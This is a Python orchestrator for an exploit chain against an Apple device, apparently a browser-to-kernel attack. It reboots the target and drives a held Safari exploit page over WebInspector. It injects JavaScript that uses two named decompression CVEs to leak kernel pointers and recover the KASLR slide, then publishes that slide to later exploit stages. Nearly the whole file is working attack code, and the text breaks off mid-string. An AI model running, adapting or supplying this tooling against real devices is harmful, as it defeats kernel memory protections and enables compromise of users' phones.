#!/usr/bin/env python3
"""KASLR slide recovery for Air (host orchestrator).

Default mode (also `./pwn kaslr`):
  use the current boot (NO initial reboot) -> ensure HTTPS server ->
  reuse an existing held page or recover a fresh hold on the current boot ->
  up to N fresh-hold replicates (each = one fresh hold/page -> fresh_churn ->
  host vote -> pre-publish boot/S/hold verify -> setKaslrSlide ->
  post-publish verify -> cleanup; between replicates the page is blanked and
  the hold is re-acquired on the same boot) -> HOLD the page/slide (stay alive,
  do not reboot).

Opt-in `--overnight` mode keeps the old reboot-per-boot reliability loop:
  reboot -> [optional preflight boot gate] -> restart HTTPS server ->
  recover fresh hold -> N fresh-hold replicates -> stats -> reboot repeat.

State: <repo>/tmp/overnight_kaslr/{stats.jsonl,slides.jsonl,summary.json,
overnight.log,recover.log,server.log}

Canonical location: tools/overnight_kaslr.py (repo-relative paths; the old
checkout-root overnight_kaslr.py copy is stale and must not be used).
"""
import argparse
import datetime
import json
import math
import os
import re
import ssl
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

TOOLS_DIR = Path(__file__).resolve().parent
REPO = (os.environ.get("OVERNIGHT_REPO")
        or str(Path(__file__).resolve().parents[1]))
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))
import kernelcache_fetch as KCF  # noqa: E402
import pwn_pmd  # noqa: E402
from pwn_backend_air import hid_argv  # noqa: E402

UDID = os.environ.get("W18_UDID") or "00008150-001C64E234D2401C"
OUT = Path(REPO) / "tmp" / "overnight_kaslr"
LOG = OUT / "overnight.log"
STATS = OUT / "stats.jsonl"
SLIDES = OUT / "slides.jsonl"
SUMMARY = OUT / "summary.json"
DATA_DIR = Path(os.environ.get("OVERNIGHT_DATA")
                or os.environ.get("W18_DATA")
                or (Path(REPO) / "data"))
RECOVERY_STATE = DATA_DIR / "state" / "recovery.json"
RECOVERY_PASSES = DATA_DIR / "state" / "recovery-passes.jsonl"
HOLD_MARKER = DATA_DIR / "state" / "recovery-HOLD-OK.json"
KC = (os.environ.get("OVERNIGHT_KC")
      or os.environ.get("KERNELCACHE_PATH")
      or str(KCF.default_cache_path(REPO)))
FRESH_JS = Path(REPO) / "tools" / "kaslr_fresh_exp.js"
HOST_VOTER = Path(REPO) / "tools" / "kaslr_slide_host.py"
W18EVAL_POLL = Path(REPO) / "tools" / "w18eval_poll.py"
W18EVAL = os.environ.get("W18EVAL") or str(Path(REPO) / "tools" / "w18eval.py")
W18EVAL_CWD = os.environ.get("W18EVAL_CWD", str(REPO))
PY = os.environ.get("OVERNIGHT_PY") or os.environ.get("PY") or sys.executable
PMD_ARGV = pwn_pmd.argv(os.environ.get("OVERNIGHT_PMD"), python=PY)
ENV = os.environ.copy()
# Canonical preclose is required; never inherit a skip-prelose opt-out.
ENV.pop("W18_CLEAN_SKIP_PRECLOSE", None)
ENV["PATH"] = ":".join([
    str(Path(PY).parent), ENV.get("PATH", "")])
ENV["PY"] = PY


def _env_int(name, default):
    try:
        v = os.environ.get(name)
        if v is None or str(v).strip() == "":
            return int(default)
        return int(str(v).strip(), 0)
    except (TypeError, ValueError):
        return int(default)


def _env_float(name, default):
    try:
        v = os.environ.get(name)
        if v is None or str(v).strip() == "":
            return float(default)
        return float(str(v).strip())
    except (TypeError, ValueError):
        return float(default)


def _env_bool(name, default):
    v = os.environ.get(name)
    if v is None or str(v).strip() == "":
        return bool(default)
    return str(v).strip().lower() in ("1", "true", "yes", "on")


def _env_str(name, default):
    v = os.environ.get(name)
    if v is None or str(v).strip() == "":
        return str(default)
    return str(v).strip()


def _norm_xattr_mode(v):
    s = str(v or "").strip().lower().replace("-", "").replace("_", "")
    if s in ("lzfse", "lzbitmap"):
        return s
    return None


XATTR_META = {
    "lzfse": {"name": "LZFSE", "cve": "CVE-2026-132470",
              "plain": 698, "xattr_bytes": 58},
    "lzbitmap": {"name": "LZBITMAP", "cve": "CVE-2026-113910",
                 "plain": 0, "xattr_bytes": 370},
}
XATTR_MODE = _norm_xattr_mode(_env_str("OVERNIGHT_BUG", "lzfse")) or "lzfse"


def xattr_meta(mode=None):
    return XATTR_META.get(mode or XATTR_MODE, XATTR_META["lzfse"])


MAX_CYCLES = _env_int("OVERNIGHT_MAX_CYCLES", 0)
REPLICATES_PER_BOOT = _env_int(
    "OVERNIGHT_REPLICATES_PER_BOOT",
    _env_int("OVERNIGHT_MAX_PAGES", 5))
if REPLICATES_PER_BOOT < 1:
    REPLICATES_PER_BOOT = 1
REPLICATES_PER_PAGE = _env_int("OVERNIGHT_REPLICATES_PER_PAGE", 2)
if REPLICATES_PER_PAGE < 1:
    REPLICATES_PER_PAGE = 1
# Backward-compatible alias used by the old script/env.
MAX_PAGES = REPLICATES_PER_BOOT
HOLD_ATTEMPTS = _env_int("OVERNIGHT_HOLD_ATTEMPTS", 2)
if HOLD_ATTEMPTS < 1:
    HOLD_ATTEMPTS = 1
MAX_HOLD_ATTEMPTS = HOLD_ATTEMPTS
MAX_SAMPLES = _env_int("OVERNIGHT_MAX_SAMPLES", 220)
if MAX_SAMPLES > 300:
    MAX_SAMPLES = 300
if MAX_SAMPLES < 1:
    MAX_SAMPLES = 1
PACE_MS = _env_int("OVERNIGHT_PACE_MS", 100)
if PACE_MS < 0:
    PACE_MS = 0
PREFLIGHT = _env_bool("OVERNIGHT_PREFLIGHT", False)
PREFLIGHT_TIMEOUT = _env_float("OVERNIGHT_PREFLIGHT_TIMEOUT", 180.0)
RECOVER_TIMEOUT = _env_float("OVERNIGHT_RECOVER_TIMEOUT", 300.0)
MAX_BAD_BOOTS = _env_int("OVERNIGHT_MAX_BAD_BOOTS", 0)
EXPECTED_KC_UUID = (os.environ.get("OVERNIGHT_KC_UUID")
                    or "A5A62616-FA9C-337E-9C97-41BB2D427C63").strip().upper()
CLEANUP = _env_bool("OVERNIGHT_CLEANUP", True)
CLEANUP_MAX_FILES = _env_int("OVERNIGHT_CLEANUP_MAX_FILES", 32)
if CLEANUP_MAX_FILES < 0:
    CLEANUP_MAX_FILES = 0
CAPTURE_MARGIN_S = _env_float("OVERNIGHT_CAPTURE_MARGIN_S", 120.0)
POLL_INTERVAL_S = _env_float("OVERNIGHT_POLL_INTERVAL", 1.0)
LOG_MAX_BYTES = _env_int("OVERNIGHT_LOG_MAX_BYTES", 5 * 1024 * 1024)
HOLD_POLL_S = _env_float("KASLR_HOLD_POLL_S", 15.0)
HOLD_HEARTBEAT_S = _env_float("KASLR_HOLD_HEARTBEAT_S", 60.0)


def now_iso():
    return datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def log(msg):
    line = "[%s] %s" % (now_iso(), msg)
    print(line, flush=True)


def _parse_iso_epoch(value):
    if not value:
        return None
    s = str(value).strip()
    for fmt in ("%Y-%m-%dT%H:%M:%SZ", "%Y-%m-%dT%H:%M:%S.%fZ"):
        try:
            return datetime.datetime.strptime(
                s, fmt).replace(tzinfo=datetime.timezone.utc).timestamp()
        except ValueError:
            pass
    return None


def rotate_logs(max_bytes=None):
    """Simple startup size cap: rotate large *.log -> *.log.1."""
    cap = LOG_MAX_BYTES if max_bytes is None else int(max_bytes)
    rotated = []
    if cap <= 0:
        return rotated
    for name in ("overnight.log", "recover.log", "server.log"):
        p = OUT / name
        try:
            if not p.exists() or p.stat().st_size <= cap:
                continue
            dst = p.with_name(p.name + ".1")
            try:
                if dst.exists():
                    dst.unlink()
            except OSError:
                pass
            os.replace(p, dst)
            rotated.append(str(p))
        except OSError:
            pass
    return rotated


def run_capture(cmd, timeout=30, cwd=None, env=None):
    try:
        p = subprocess.run(cmd, cwd=cwd, env=env or ENV, capture_output=True,
                           text=True, timeout=timeout, stdin=subprocess.DEVNULL)
        return p.returncode, (p.stdout or ""), (p.stderr or "")
    except subprocess.TimeoutExpired:
        return 124, "", "timeout"
    except Exception as exc:
        return 125, "", repr(exc)


def get_boot_id():
    rc, out, err = run_capture(
        PMD_ARGV + ["lockdown", "get", "--udid", UDID, "", "BootSessionID"],
        timeout=25)
    if rc != 0:
        return ""
    return out.strip().strip('"').replace("\r", "").replace("\n", "")


def wait_boot_id(retries=6, delay=2.0):
    """Read BootSessionID with bounded retries (USB may be re-enumerating)."""
    last = ""
    for i in range(max(1, int(retries))):
        last = get_boot_id()
        if last:
            return last
        if i + 1 < max(1, int(retries)):
            time.sleep(max(0.0, float(delay)))
    return last


def blank_page_before_reboot():
    try:
        r = w18('try{location.replace("about:blank");"blanking";}catch(e){"err"}', timeout=12)
        log("pre-reboot blank page=%s" % json.dumps(r)[:160])
    except Exception as exc:
        log("pre-reboot blank exception %r" % (exc,))
    time.sleep(2)


def reboot_and_wait(old_boot, timeout=140):
    blank_page_before_reboot()
    log("rebooting device (old boot=%s)" % old_boot)
    rc, out, err = run_capture(
        PMD_ARGV + ["diagnostics", "restart", "--udid", UDID], timeout=30)
    if rc != 0:
        log("reboot command rc=%s err=%s" % (rc, (err or out)[-200:]))
    t0 = time.time()
    new_boot = ""
    while time.time() - t0 < timeout:
        time.sleep(5)
        bid = get_boot_id()
        if bid and bid != old_boot:
            new_boot = bid
            break
    if not new_boot:
        raise RuntimeError("boot did not change within %ss (old=%s last=%s)" % (timeout, old_boot, get_boot_id()))
    log("new boot=%s after %.1fs" % (new_boot, time.time() - t0))
    time.sleep(5)
    # wake/unlock if the screen is at the lock screen
    try:
        swipe_argv = hid_argv(
            PMD_ARGV, UDID, "swipe",
            "--from-x", "0.5", "--from-y", "0.95",
            "--to-x", "0.5", "--to-y", "0.25", "--steps", "20")
        run_capture(swipe_argv, timeout=25)
    except Exception as exc:
        log("wake swipe skipped: %r" % (exc,))
    time.sleep(1)
    return new_boot


def http_status(timeout=5):
    ctx = ssl._create_unverified_context()
    req = urllib.request.Request("https://127.0.0.1:8443/status", headers={"Cache-Control": "no-store"})
    with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


def restart_server():
    # Stop whatever is listening on 8443 (old serve process / old public_host).
    rc, out, _ = run_capture(["lsof", "-tiTCP:8443", "-sTCP:LISTEN"], timeout=10)
    pids = [p.strip() for p in (out or "").splitlines() if p.strip()]
    for pid in pids:
        log("stopping old server pid=%s" % pid)
        run_capture(["kill", "-INT", pid], timeout=10)
    time.sleep(2)
    rc, out, _ = run_capture(["lsof", "-tiTCP:8443", "-sTCP:LISTEN"], timeout=10)
    for pid in [p.strip() for p in (out or "").splitlines() if p.strip()]:
        run_capture(["kill", "-TERM", pid], timeout=10)
    time.sleep(1)
    server_log = open(OUT / "server.log", "ab", buffering=0)
    server_log.write(("\n# overnight server start %s\n" % now_iso()).encode())
    proc = subprocess.Popen(["./pwn", "serve", "--port", "8443"], cwd=REPO, env=ENV,
                            stdin=subprocess.DEVNULL, stdout=server_log,
                            stderr=subprocess.STDOUT, start_new_session=True)
    t0 = time.time()
    last_err = ""
    while time.time() - t0 < 25:
        time.sleep(1)
        try:
            st = http_status(timeout=3)
            host = (st.get("listener") or {}).get("public_host") or ""
            if host:
                base = "https://%s:8443" % host
                log("server up pid=%s host=%s" % (proc.pid, base))
                return base
        except Exception as exc:
            last_err = repr(exc)
    raise RuntimeError("server did not become ready: %s" % last_err)


def ensure_server():
    """Reuse a healthy local :8443 server when present; otherwise start one."""
    try:
        st = http_status(timeout=3)
        host = (st.get("listener") or {}).get("public_host") or ""
        if host:
            base = "https://%s:8443" % host
            log("server reuse host=%s" % base)
            return base
    except Exception:
        pass
    return restart_server()


def preflight_probe():
    """Feature-flagged fast boot draw gate via existing `./pwn preflight`."""
    if not PREFLIGHT:
        return {"enabled": False, "verdict": "SKIPPED", "d": "", "boot": ""}
    cmd = ["./pwn", "preflight", "--json", "--no-reroll",
           "--max", "1", "--confirm-probes", "1", "--confirm-bad", "1"]
    log("preflight probe start timeout=%.0fs" % PREFLIGHT_TIMEOUT)
    rc, out, err = run_capture(cmd, timeout=PREFLIGHT_TIMEOUT, cwd=REPO)
    doc = None
    for line in reversed((out or "").splitlines()):
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            cand = json.loads(line)
        except Exception:
            continue
        if isinstance(cand, dict) and "verdict" in cand:
            doc = cand
            break
    if not isinstance(doc, dict):
        v = "UNKNOWN"
        if rc == 124:
            v = "UNKNOWN"
        res = {"enabled": True, "verdict": v, "d": "", "boot": "",
               "rc": rc, "error": "no-json" if rc != 124 else "timeout",
               "stderr": (err or "")[-200:]}
    else:
        res = {"enabled": True, "verdict": doc.get("verdict") or "UNKNOWN",
               "d": doc.get("d") or "", "boot": doc.get("boot") or "",
               "rc": rc, "stop": doc.get("stop"), "doc": doc}
    log("preflight verdict=%s D=%s boot=%s rc=%s" % (
        res.get("verdict"), res.get("d") or "none",
        res.get("boot") or "?", res.get("rc")))
    return res


def w18(expr, timeout=30, needle=""):
    cmd = [PY, W18EVAL, UDID, needle, "1", "0.5", expr]
    rc, out, err = run_capture(cmd, timeout=timeout, cwd=W18EVAL_CWD)
    lines = [l.strip() for l in (out or "").splitlines() if l.strip().startswith("{")]
    if not lines:
        return {"error": "no-json", "rc": rc, "stdout": (out or "")[-300:], "stderr": (err or "")[-300:]}
    try:
        doc = json.loads(lines[-1])
    except Exception as e:
        return {"error": "bad-json", "detail": repr(e), "line": lines[-1][:300]}
    if doc.get("error"):
        return {"error": doc.get("error"), "doc": doc}
    results = doc.get("results") or []
    if not results:
        return {"error": "no-results", "doc": doc}
    r = results[0]
    if isinstance(r, dict) and "value" in r and isinstance(r["value"], str):
        r = r["value"]
    if isinstance(r, str):
        try:
            return json.loads(r)
        except Exception:
            return {"text": r}
    return r if isinstance(r, dict) else {"value": r}


PAGE_EXPR = r'''(()=>{try{
  var f=document.getElementById("nc8x-hb-frame");
  var d=f?f.contentDocument:null;
  var w=f?f.contentWindow:null;
  var S=null;
  try {
    if (window.__pg && window.__pg.S != null) {
      S = (typeof window.__pg.S === "bigint") ? "0x"+window.__pg.S.toString(16) : String(window.__pg.S);
      if (S && S.indexOf("0x") !== 0 && /^\d+$/.test(S)) S = "0x"+BigInt(S).toString(16);
    }
  } catch(e) {}
  return JSON.stringify({
    href: location.href,
    title: document.title,
    hasSys: !!(window.sys && window.sys.kaslr),
    g: window.__pg ? window.__pg.g : null,
    S: S,
    frame: !!f,
    hasSet: (typeof window.setKaslrSlide === "function") || !!(w && typeof w.setKaslrSlide === "function"),
    widgetS: d && d.getElementById("wS") ? d.getElementById("wS").textContent : null,
    widgetK: d && d.getElementById("wKaslr") ? d.getElementById("wKaslr").textContent : null,
    w18status: (typeof window.w18status !== "undefined") ? window.w18status : null,
    w18ready: (typeof window.w18ready !== "undefined") ? window.w18ready : null
  });
}catch(e){return JSON.stringify({err:String(e&&e.stack||e)});}})()'''


def page_info(needle=""):
    return w18(PAGE_EXPR, timeout=25, needle=needle)


# Page needles tried in order.  The held chain page reports either
# https://sl0p.ra1n/ (the /r opener) or the w18-gcquiet URL; a late Safari
# session-restore can leave an about:blank tab that the empty needle matches
# first, which would shadow the held page.  Retry with the specific needles
# before giving up on a boot.
PAGE_NEEDLES = ["", "sl0p.ra1n", "w18-gcquiet"]
LAST_NEEDLE = {"needle": ""}


def page_matches(info, expected_S=None, require_S=True):
    if not isinstance(info, dict) or info.get("error") or info.get("err"):
        return False
    if not info.get("hasSys") or info.get("g") != 1:
        return False
    if not info.get("frame") or not info.get("hasSet"):
        return False
    S = info.get("S")
    if require_S:
        if not S:
            return False
        if expected_S and str(S).lower() != str(expected_S).lower():
            return False
    return True


def page_ready(timeout=50):
    t0 = time.time()
    last = {}
    while time.time() - t0 < timeout:
        for needle in PAGE_NEEDLES:
            info = page_info(needle)
            last = info
            if page_matches(info):
                if needle:
                    log("page_ready matched via needle %r href=%s" %
                        (needle, (info.get("href") or "")[:120]))
                LAST_NEEDLE["needle"] = needle
                return info
            if time.time() - t0 >= timeout:
                break
        time.sleep(2)
    log("page_ready timeout last=%s" % json.dumps(last)[:300])
    return None


def read_recovery_state():
    try:
        doc = json.loads(RECOVERY_STATE.read_text())
        return doc if isinstance(doc, dict) else {}
    except (OSError, ValueError):
        return {}


def read_last_pass(state_doc=None):
    if isinstance(state_doc, dict) and isinstance(state_doc.get("last_pass"), dict):
        return state_doc["last_pass"]
    try:
        lines = [l for l in RECOVERY_PASSES.read_text().splitlines() if l.strip()]
        for line in reversed(lines):
            try:
                doc = json.loads(line)
            except ValueError:
                continue
            if isinstance(doc, dict):
                return doc
    except OSError:
        pass
    return {}


def recover_log_tail(max_bytes=4000):
    try:
        with open(OUT / "recover.log", "rb") as fh:
            fh.seek(0, os.SEEK_END)
            size = fh.tell()
            fh.seek(max(0, size - max_bytes))
            return fh.read().decode("utf-8", "replace")
    except OSError:
        return ""


def classify_recovery(rc, state_doc=None, pass_rec=None, log_tail=""):
    """Classify a recover attempt from rc + recovery.json/last_pass/log."""
    state_doc = state_doc if isinstance(state_doc, dict) else {}
    pass_rec = pass_rec if isinstance(pass_rec, dict) else {}
    last = state_doc.get("last_pass") if isinstance(state_doc.get("last_pass"), dict) else {}
    verdicts = set()
    for src in (state_doc, pass_rec, last):
        if not isinstance(src, dict):
            continue
        for key in ("verdict", "state"):
            v = src.get(key)
            if isinstance(v, str) and v:
                verdicts.add(v.upper())
    detail_bits = ["rc=%s" % rc]
    for label, src in (("state", state_doc), ("pass", pass_rec), ("last", last)):
        v = src.get("verdict") if isinstance(src, dict) else ""
        if v:
            detail_bits.append("%s_verdict=%s" % (label, v))
    probeD = (state_doc.get("probeD")
              or (last or {}).get("probeD")
              or (last or {}).get("D")
              or (pass_rec or {}).get("probeD")
              or (pass_rec or {}).get("D") or "")
    if probeD:
        detail_bits.append("probeD=%s" % probeD)
    detail = " ".join(detail_bits)

    if rc == 124:
        return "TIMEOUT", detail
    if rc == 3 or "BUSY" in verdicts:
        return "BUSY", detail
    if rc == 7 or "BOOT_MISMATCH" in verdicts:
        return "BOOT_MISMATCH", detail
    if "D_ZERO" in verdicts:
        return "D_ZERO", detail
    if "RELOAD" in verdicts:
        return "RELOAD", detail
    if rc == 0:
        if not verdicts or "HOLD_OK" in verdicts:
            return "HOLD_OK", detail
        return "HOLD_OK", detail
    low_log = (log_tail or "").lower()
    if "d_zero" in log_tail or "d=0x0" in low_log or "bad-draw" in low_log:
        return "D_ZERO", detail
    if "boot_mismatch" in low_log or "boot-mismatch" in low_log:
        return "BOOT_MISMATCH", detail
    if "reload" in low_log and "verdict=reload" in low_log:
        return "RELOAD", detail
    if "timeout" in low_log:
        return "TIMEOUT", detail
    return "OTHER", detail


def recover_hold(base):
    """Run the proven recover recipe and classify its verdict."""
    log("recover hold base=%s" % base)
    OUT.mkdir(parents=True, exist_ok=True)
    rlog = open(OUT / "recover.log", "ab", buffering=0)
    rlog.write(("\n# recover %s base=%s\n" % (now_iso(), base)).encode())
    renv = ENV.copy()
    renv.pop("W18_CLEAN_SKIP_PRECLOSE", None)
    renv.update({
        "W18_OPEN_MODE": "eval",
        "W18_FQ_PRECLOSE_SETTLE_S": "2",
        "W18_CLEAN_PRECLOSE_ROUNDS": "1",
        "W18_CLEAN_FRESH_WAIT_S": "15",
        "W18_CLEAN_CLOSE_ROUNDS": "8",
        "W18_RECOVER_RELOAD_RETRIES": "10",
    })
    cmd = ["./pwn", "recover", "--attach-server", base, "--no-probe",
           "--once", "--clear-hold", "--d-zero-grace-s", "2",
           "--d-zero-reloads", "0"]
    rc = 124
    try:
        p = subprocess.run(cmd, cwd=REPO, env=renv, stdin=subprocess.DEVNULL,
                           stdout=rlog, stderr=subprocess.STDOUT,
                           timeout=RECOVER_TIMEOUT)
        rc = p.returncode
    except subprocess.TimeoutExpired:
        rc = 124
    except Exception as exc:
        log("recover exception %r" % (exc,))
        rc = 125
    finally:
        try:
            rlog.close()
        except Exception:
            pass
    state_doc = read_recovery_state()
    pass_rec = read_last_pass(state_doc)
    verdict, detail = classify_recovery(rc, state_doc, pass_rec,
                                        recover_log_tail())
    probeD = (state_doc.get("probeD") or (pass_rec or {}).get("probeD")
              or (pass_rec or {}).get("D") or "")
    log("recover rc=%s verdict=%s detail=%s" % (rc, verdict, detail))
    res = {"ok": False, "verdict": verdict, "detail": detail, "rc": rc,
           "state": state_doc, "last_pass": pass_rec, "probeD": probeD,
           "info": None}
    if verdict != "HOLD_OK":
        return res
    info = page_ready(45)
    if not info:
        res["verdict"] = "OTHER"
        res["detail"] = (detail + " page_not_ready").strip()
        return res
    res["ok"] = True
    res["info"] = info
    return res


def hold_marker_ready():
    try:
        raw = HOLD_MARKER.read_text()
        doc = json.loads(raw)
    except (OSError, ValueError):
        return False
    if not isinstance(doc, dict):
        return False
    if doc.get("ok") is False or doc.get("verified") is False:
        return False
    return True


def verify_before_publish(boot, expected_S):
    """Immediately before publish: re-check BootSessionID, page S, hold."""
    cur_boot = get_boot_id()
    boot_match = bool(cur_boot and boot and cur_boot == boot)
    info = None
    tried = []
    needles = [LAST_NEEDLE.get("needle", "")]
    for n in PAGE_NEEDLES:
        if n not in needles:
            needles.append(n)
    for n in needles:
        tried.append(n)
        inf = page_info(n)
        if page_matches(inf, expected_S):
            info = inf
            LAST_NEEDLE["needle"] = n
            break
        if info is None and isinstance(inf, dict) and not inf.get("error"):
            info = inf
    page_ok = page_matches(info, expected_S)
    marker_ok = hold_marker_ready()
    ok = bool(boot_match and page_ok and marker_ok)
    return {
        "ok": ok, "boot_match": boot_match, "boot": cur_boot,
        "expected_boot": boot, "page_ok": page_ok,
        "page_S": (info or {}).get("S") if isinstance(info, dict) else None,
        "expected_S": expected_S, "marker_ok": marker_ok,
        "page": info or {}, "needles": tried,
    }


def blank_page_for_fresh_hold():
    r = w18('try{location.replace("about:blank");"blanking";}catch(e){"err"}',
            timeout=20, needle=LAST_NEEDLE["needle"])
    log("fresh-hold blank eval=%s" % json.dumps(r)[:160])
    time.sleep(2)
    return r


def fresh_hold_after_page(base, expected_boot, expected_S=None):
    """Deliberate blank -> clear/recover hold on the same boot -> verify."""
    log("fresh_hold_after_page boot=%s S=%s" % (expected_boot, expected_S))
    blank_page_for_fresh_hold()
    res = recover_hold(base)
    if not res.get("ok") or not res.get("info"):
        log("fresh_hold_after_page recover failed verdict=%s detail=%s" % (
            res.get("verdict"), res.get("detail")))
        return None
    cur_boot = get_boot_id()
    if not cur_boot or cur_boot != expected_boot:
        log("fresh_hold_after_page boot mismatch expected=%s got=%s" % (
            expected_boot, cur_boot))
        return None
    info = res.get("info")
    if not page_matches(info, expected_S):
        log("fresh_hold_after_page page/S mismatch info=%s" % (
            json.dumps(info)[:200]))
        return None
    if expected_S and str(info.get("S")) != str(expected_S):
        log("fresh_hold_after_page S changed expected=%s got=%s" % (
            expected_S, info.get("S")))
        return None
    return info


def reload_page():
    r = w18('location.reload(); "reloading"', timeout=20, needle=LAST_NEEDLE["needle"])
    log("reload eval=%s" % json.dumps(r)[:160])
    time.sleep(3)
    return page_ready(60)


def held_page_ready(expected_boot, expected_S=None, timeout=10):
    """Confirm the current held page is still usable without refreshing it.

    After a capture miss the held page often still has window.sys, __pg.g=1,
    the same S, and the hold marker.  Reusing it for one more replicate avoids
    blanking/killing Safari and risking loss of a good boot.  Reloading the
    chain page directly is NOT safe: the reloaded page can fail to rebuild
    window.sys while recovery's pre-open proof still accepts the live URL.
    """
    cur_boot = get_boot_id()
    if not cur_boot or cur_boot != expected_boot:
        log("held_page_ready boot mismatch expected=%s got=%s" % (
            expected_boot, cur_boot))
        return None
    info = page_ready(timeout)
    if not info:
        return None
    if not page_matches(info, expected_S):
        log("held_page_ready page/S mismatch info=%s" % (
            json.dumps(info)[:200]))
        return None
    if expected_S and str(info.get("S")) != str(expected_S):
        log("held_page_ready S changed expected=%s got=%s" % (
            expected_S, info.get("S")))
        return None
    out = dict(info)
    out["refresh_method"] = "reuse"
    return out


def refresh_hold_after_page(base, expected_boot, expected_S=None):
    """Between pages on one boot: blank -> same-boot recover, with retries.

    The blank forces PROOF_STALE so recovery does a real FQ + open instead of
    accepting a stale chain URL via the pre-open global proof.  Retry within
    the same boot so a transient FQ_FAIL/RELOAD does not discard a good boot.
    Never reboots or changes boot.
    """
    log("refresh_hold_after_page boot=%s S=%s" % (expected_boot, expected_S))
    attempts = max(1, HOLD_ATTEMPTS)
    for ha in range(1, attempts + 1):
        blank_page_for_fresh_hold()
        res = recover_hold(base)
        info = res.get("info")
        if res.get("ok") and info and page_matches(info, expected_S):
            cur_boot = get_boot_id()
            if not cur_boot or cur_boot != expected_boot:
                log("refresh_hold_after_page boot mismatch expected=%s "
                    "got=%s" % (expected_boot, cur_boot))
                return None
            if not page_matches(info, expected_S):
                log("refresh_hold_after_page page/S mismatch info=%s" % (
                    json.dumps(info)[:200]))
                return None
            if expected_S and str(info.get("S")) != str(expected_S):
                log("refresh_hold_after_page S changed expected=%s got=%s" % (
                    expected_S, info.get("S")))
                return None
            log("refresh_hold_after_page ok method=blank_recover attempt=%s/%s "
                "S=%s" % (ha, attempts, info.get("S")))
            out = dict(info)
            out["refresh_method"] = "blank_recover"
            return out
        log("refresh_hold_after_page attempt %s/%s failed verdict=%s "
            "detail=%s" % (ha, attempts, res.get("verdict"),
                           res.get("detail")))
    return None


STATE_EXPR = r'''(()=>{try{
  var t=window.__kasFresh;
  if(!t)return JSON.stringify({error:"no-state"});
  var hs=null;
  try { if (t.hits && t.hits.length) hs=t.hits[t.hits.length-1].s; } catch(e0) {}
  return JSON.stringify({
    running:t.running, done:t.done, stop:t.stop, phase:t.phase,
    xattrMode:t.xattrMode, xattrBytes:(window.sys&&window.sys.kaslr&&window.sys.kaslr.MODES&&window.sys.kaslr.MODES[t.xattrMode]?window.sys.kaslr.MODES[t.xattrMode].xattrBytes:null),
    samples:t.samples, ok:t.ok, fail:t.fail, foreign:t.foreign,
    kptrMax:t.kptrMax, cleanMax:t.cleanKptrMax,
    chainPages:t.chainPages, chainBest:t.chainBest,
    framePairs:t.framePairs, stackPages:t.stackPages,
    words:t.words?t.words.length:0, bandLos:t.bandLos?t.bandLos.length:0,
    distinct:t.distinctCount, dup:t.dupDraws,
    err:t.err, abort:t.abort, elapsedMs:t.elapsedMs,
    chainDetails:t.chainDetails||[], bfree:t.bfree, holdCheck:t.holdCheck,
    snaps:t.snaps?t.snaps.length:0, hitSample:hs,
    workers:t.workers, spawnFail:t.spawnFail,
    pressureCalls:t.pressureCalls, pressureBytes:t.pressureBytes,
    fastDraws:t.fastDraws, fastCalibrations:t.fastCalibrations,
    fastFallbacks:t.fastFallbacks, cleanSamples:t.cleanSampleCount
  });
}catch(e){return JSON.stringify({error:String(e&&e.stack||e)});}})()'''


def _parse_last_json(out):
    for line in reversed((out or "").splitlines()):
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            doc = json.loads(line)
        except Exception:
            continue
        if isinstance(doc, dict):
            return doc
    return None


def fresh_run(S):
    cfg = {
        "maxSamples": MAX_SAMPLES, "paceMs": PACE_MS,
        "xattrMode": XATTR_MODE,
        "pressureCalls": 18, "pressureBufMB": 8, "callsPerPressureFile": 2,
        "workers": 120, "workerIdleMs": 1500, "waitAfterChurnMs": 6000,
        "fastFresh": True, "keepPressure": False, "stopOnChain": True,
        "captureHex": True, "captureKptr": 8, "cleanKptrAlert": 4,
        "expectedS": S,
    }
    OUT.mkdir(parents=True, exist_ok=True)
    body = OUT / "overnight_fresh_body.js"
    body.write_text("window.__kasFreshCfg = %s;\n(function(){\n%s\n})();\n" % (
        json.dumps(cfg), FRESH_JS.read_text()))
    timeout = max(30.0, (MAX_SAMPLES * PACE_MS / 1000.0) + CAPTURE_MARGIN_S)
    t0 = time.time()
    needle = LAST_NEEDLE.get("needle", "")
    # Preferred transport: one WebInspector attach that starts and polls in
    # the same session.
    if W18EVAL_POLL.exists():
        cmd = [PY, str(W18EVAL_POLL), UDID, needle, "@" + str(body),
               STATE_EXPR, "--timeout", "%.1f" % timeout,
               "--interval", "%.2f" % POLL_INTERVAL_S]
        rc, out, err = run_capture(cmd, timeout=timeout + 30.0, cwd=REPO)
        doc = _parse_last_json(out)
        if rc == 0 and isinstance(doc, dict) and not doc.get("error"):
            state = doc.get("state")
            if isinstance(state, str):
                try:
                    state = json.loads(state)
                except Exception:
                    state = {"error": "bad-state-json", "text": state[:200]}
            if isinstance(state, dict):
                state = dict(state)
                state["transport"] = "w18eval_poll"
                state["wrapper_seconds"] = round(time.time() - t0, 2)
                state["polls"] = doc.get("polls")
                state["helper_elapsed"] = doc.get("elapsed")
                if state.get("running") is not False:
                    state.setdefault("error", "fresh-timeout")
                log("fresh poll transport=w18eval_poll elapsed=%.2f polls=%s stop=%s samples=%s" % (
                    state["wrapper_seconds"], doc.get("polls"),
                    state.get("stop"), state.get("samples")))
                return state
        log("w18eval_poll failed rc=%s doc=%s; falling back to w18eval start+poll" % (
            rc, json.dumps(doc)[:200] if doc else (out or err or "")[-160:]))
    # Fallback: existing per-poll w18eval start + poll.
    r = w18("@" + str(body), timeout=35, needle=needle)
    log("fresh start eval=%s" % json.dumps(r)[:220])
    time.sleep(2)
    t1 = time.time()
    last = {}
    while time.time() - t1 < timeout:
        time.sleep(2)
        res = w18(STATE_EXPR, timeout=25, needle=needle)
        last = res
        if isinstance(res, dict) and not res.get("error") and res.get("running") is False:
            res = dict(res)
            res["transport"] = "w18eval_fallback"
            res["wrapper_seconds"] = round(time.time() - t0, 2)
            return res
        if isinstance(res, dict) and res.get("error"):
            # page may be busy/crashed; keep trying briefly
            continue
    last = dict(last or {})
    last.setdefault("error", "fresh-timeout")
    last["transport"] = "w18eval_fallback"
    last["wrapper_seconds"] = round(time.time() - t0, 2)
    return last


CLEANUP_EXPR = r'''(()=>{try{
